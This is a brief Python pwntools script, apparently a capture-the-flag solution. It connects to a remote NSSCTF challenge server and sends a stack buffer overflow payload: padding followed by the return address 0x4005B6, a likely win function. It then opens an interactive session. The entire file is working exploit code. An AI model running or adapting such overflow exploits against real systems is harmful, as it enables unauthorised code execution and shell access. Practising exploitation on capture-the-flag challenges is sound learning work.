from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node7.anna.nssctf.cn', '29090')

gif_ = 0x4005B6
payload = flat(b'a' * (0x10 + 8), gif_)

p.sendline(payload)
p.interactive()